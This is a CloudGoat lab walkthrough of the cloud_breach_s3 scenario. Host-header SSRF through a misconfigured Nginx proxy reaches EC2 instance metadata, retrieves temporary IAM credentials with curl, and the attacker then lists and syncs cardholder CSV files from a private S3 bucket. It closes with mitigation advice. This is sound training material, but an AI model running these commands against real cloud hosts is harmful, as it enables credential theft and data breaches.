Lab cloud_breach_s3

Overview: cloud_breach_s3 is a CloudGoat scenario that demonstrates how an attacker with no initial AWS access can exploit a misconfigured EC2 reverse proxy to obtain temporary IAM credentials through the EC2 Instance Metadata Service (IMDS).
Using these credentials, the attacker can enumerate AWS permissions, discover a private S3 bucket, and download confidential files.

Objective: To understand how a reverse proxy misconfiguration can lead to credential exposure and unauthorized access to sensitive S3 data.

Resources involved:
EC2: Hosts the vulnerable reverse proxy.
S3: Stores confidential files.
IAM Instance Profile: Provides permissions to the EC2 instance.
IMDS: Exposes instance metadata and temporary credentials.

Attack Structure: Starting as an anonymous attacker with no AWS privileges, exploit a misconfigured EC2 reverse proxy to obtain temporary IAM credentials, enumerate AWS resources, and access confidential files stored in an S3 bucket.

Scenario Objective: Download confidential files from a private S3 bucket by exploiting a misconfigured EC2 reverse proxy and obtaining temporary IAM credentials.

Approach: Identify the vulnerable EC2 reverse proxy, exploit it to access the instance metadata service (IMDS), retrieve temporary IAM credentials, enumerate AWS permissions and S3 resources, and download the confidential files.

Steps/Commands:

1. Deploy the cloudgoat Scenario: Deploy the cloud_breach_s3 scenario using CloudGoat. This provisions the vulnerable AWS infrastructure, including an EC2 instance and an S3 bucket, using Terraform.
Command: poetry run cloudgoat create cloud_breach_s3
Result: Successfully deployed the cloud_breach_s3 scenario using CloudGoat. The vulnerable AWS environment was created, including the EC2 instance and S3 bucket.

2. Identify the target EC2 instance: Obtain the public IP address of the EC2 instance. This server is running the misconfigured reverse proxy and serves as our entry point into the cloud environment.
Target IP: '<EC2_PUBLIC_IP>'
Result: Successfully identified the target EC2 public IP address.

3. Reconnaissance of the EC2 reverse proxy: Perform initial reconnaissance on the target EC2 server to identify its HTTP service, understand how the reverse proxy responds to requests, and look for potential misconfigurations.

Command 1: curl -I http://<EC2_PUBLIC_IP>
Purpose: Sends an HTTP HEAD request to inspect the server's response headers, status code, and web-server information.

Command 2: curl -v http://<EC2_PUBLIC_IP>
Purpose: Displays detailed connection information, HTTP request/response headers, and the server's response.

Result:
The target is running Nginx 1.18.0 on Ubuntu.
The server responds with HTTP 400 Bad Request.
The response explicitly states that the server is configured to proxy requests to the EC2 metadata service.
It instructs us to modify the HTTP Host header.

Finding: Normally, the Host header tells a web server which hostname the client wants to access.
Here, the reverse proxy appears to use that header to determine where requests should be forwarded. This creates a potential Server-Side Request Forgery (SSRF) vulnerability.

Important Finding: The server's error message reveals that the reverse proxy is designed to interact with the EC2 metadata service.

4. Exploit Host Header misconfiguration

Command: curl -i http://<EC2_PUBLIC_IP> -H "Host: 169.254.169.254"

Result:
Received HTTP/1.1 200 OK.
The response came from the EC2 metadata service through the reverse proxy.
Retrieved the available metadata API versions.
Confirmed that changing the Host header allows access to internal EC2 metadata.

5. Enumerate EC2 instance metadata

Command: curl http://<EC2_PUBLIC_IP>/latest/meta-data/ -H "Host: 169.254.169.254" 

Result:
Successfully retrieved the EC2 metadata directory.
Identified several instance information endpoints.
Found the iam/ directory, which indicates that IAM-related metadata is available.
Confirmed that the metadata service is accessible through the vulnerable reverse proxy.

Important Finding: The iam/ directory is particularly important because it can contain information about the IAM instance profile attached to the EC2 instance.
This could lead us to temporary AWS credentials.

6. Identify IAM security credentials endpoint

Command: curl http://<EC2_PUBLIC_IP>/latest/meta-data/iam/ -H "Host: 169.254.169.254"

Result:
Identified the info endpoint.
Identified the security-credentials/ directory.
Confirmed that the instance exposes an endpoint for IAM security credentials.

Understanding: The security-credentials/ endpoint is important because it can expose temporary credentials associated with the EC2 instance's IAM role.

7. Identify the IAM instance role

Command: curl http://<EC2_PUBLIC_IP>/latest/meta-data/iam/security-credentials/ -H "Host: 169.254.169.254"

Result:
Successfully identified the IAM role.
The EC2 instance has an attached IAM role named <EC2_IAM_ROLE>.
This role is associated with the instance's temporary security credentials.

Understanding: An IAM instance profile allows an EC2 instance to obtain temporary AWS credentials associated with an IAM role.

8. Retrieve temporary IAM credentials: Query the EC2 metadata service using the identified IAM role name to retrieve its temporary security credentials.

Command: curl http://<EC2_PUBLIC_IP>/latest/meta-data/iam/security-credentials/<EC2_IAM_ROLE> -H "Host: 169.254.169.254"

Purpose: Retrieve the temporary AWS credentials associated with the EC2 instance's IAM role.

Result: 
The metadata service returned a successful response containing:
Successfully retrieved temporary IAM credentials (AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN).
Identified the credentials as AWS-HMAC type.
Confirmed that the credentials belong to the EC2 instance's IAM role.

Understanding Findings: EC2 instance profiles provide temporary credentials to applications running on EC2 instances. Because our reverse proxy exposed IMDS, an external attacker could retrieve those credentials.

9. Configure AWS CLI with temporary credentials
Command: export AWS_ACCESS_KEY_ID="Temp_ACCESS_KEY"
	 export AWS_SECRET_ACCESS_KEY="Temp_SECRET_KEY"
	 export AWS_SESSION_TOKEN="Temp_SESSION_TOKEN"

Purpose: Authenticate AWS CLI using the temporary credentials obtained through the metadata service.

Verify the Identity Using:
Command: aws sts get-caller-identity

Result: Successfully authenticated to AWS using the temporary credentials obtained through the EC2 metadata service. Identified the IAM role as <EC2_IAM_ROLE>.

10. Enumerate IAM permissions and S3 access

Command 1: List attached managed policies

aws iam list-attached-role-policies --role-name <EC2_IAM_ROLE>

Result: (AccessDenied)  The role does not have permission to perform iam:ListAttachedRolePolicies.

Command 2: List inline policies

aws iam list-role-policies --role-name <EC2_IAM_ROLE>

Result: AccessDenied – The role does not have permission to perform iam:ListRolePolicies.

Command 3 – Enumerate S3 buckets

aws s3 ls

Result: S3 bucket discovered

*An IAM role doesn't need administrative permissions to cause a serious data breach. Even limited S3 permissions can expose sensitive information.

11. Enumerate S3 bucket contents

Command: aws s3 ls s3://<TARGET_S3_BUCKET>

Result:
File: cardholder_data_primary.csv,cardholder_data_secondary.csv,cardholders_corporate.csv,goat.png

12. Verify object access: Before downloading anything, let's check whether the compromised role can retrieve the objects.

Command: aws s3api head-object --bucket <TARGET_S3_BUCKET> --key cardholder_data_primary.csv

Result:
Successfully retrieved the object's metadata.
ContentLength: 58,872 bytes.
ContentType: application/octet-stream.
ServerSideEncryption: AES256.
TagCount: 3.


Understanding the finding: 
The head-object operation retrieves object metadata without downloading the actual file.
The AES256 value indicates that the object uses server-side encryption with Amazon S3-managed encryption keys (SSE-S3).
Security finding: Encryption at rest does not prevent an attacker with valid IAM permissions from retrieving the object.

13. Download the confidential files: Retrieve the discovered CSV files from the S3 bucket to demonstrate the impact of unauthorized access.

Command: mkdir -p ~/cloud_breach_s3_data 
aws s3 sync s3://<TARGET_S3_BUCKET> ~/cloud_breach_s3_data/

Result:
Successfully downloaded the S3 bucket contents.
Retrieved the confidential CSV files and image.
Stored the downloaded objects locally in ~/cloud_breach_s3_data/.

Security finding: An attacker exploited the reverse proxy misconfiguration to obtain temporary IAM credentials and access sensitive S3 objects without initially possessing AWS privileges.

14. Verify downloaded files

Command: ls -lh ~/cloud_breach_s3_data/

Result: Successfully verified four downloaded files

Conclusion: All four S3 objects are present in the local directory. The data-download objective of the cloud_breach_s3 scenario has been achieved.

Key Concepts

1. Reverse Proxy Misconfiguration: An improperly configured Nginx reverse proxy allowed attacker-controlled Host headers to influence backend requests.
2. Host Header Manipulation: Modifying the HTTP Host header allowed requests to be routed to the internal EC2 metadata service.
3. Server-Side Request Forgery (SSRF): The attacker abused the reverse proxy to make the EC2 instance access an internal service on their behalf.
4.EC2 Instance Metadata Service (IMDS): IMDS provides instance information and, when configured, temporary IAM role credentials.
5. IAM Instance Profile: EC2 instances can receive temporary AWS credentials through an attached IAM role, allowing applications to access authorized AWS resources.
6. IAM Enumeration: Identifying the assumed IAM role and testing which AWS actions were permitted or denied.
7. Amazon S3 Enumeration: Discovering accessible S3 buckets and listing their stored objects.
8. Data Exfiltration: Downloading accessible objects from the S3 bucket to a local system.

Prevention and Mitigation

1. Secure Reverse Proxy Configuration: Validate and strictly allowlist accepted Host headers. Never allow user-controlled headers to determine unrestricted backend destinations.
2. Prevent SSRF: Restrict outbound requests and proxy destinations. Block access to internal services and sensitive endpoints unless explicitly required.
3. Secure EC2 Metadata Access: Enforce IMDSv2, disable IMDSv1 where possible, and restrict access to the metadata service.
4. Apply IAM Least Privilege: Grant EC2 roles only the permissions required for their intended tasks. Avoid unnecessary S3 listing and object-reading permissions.
5. Secure S3 Buckets: Use restrictive bucket policies, block public access, and grant access only to authorized principals.
6. Protect Sensitive Data: Apply encryption at rest and in transit, and use appropriate data classification and access controls.
7. Enable Monitoring and Auditing: Use AWS CloudTrail to monitor API activity and alerts to detect unusual IAM or S3 access patterns.
8. Rotate and Protect Credentials: Never expose temporary credentials in logs, screenshots, source code, or public repositories. Investigate and respond immediately if credentials are exposed.
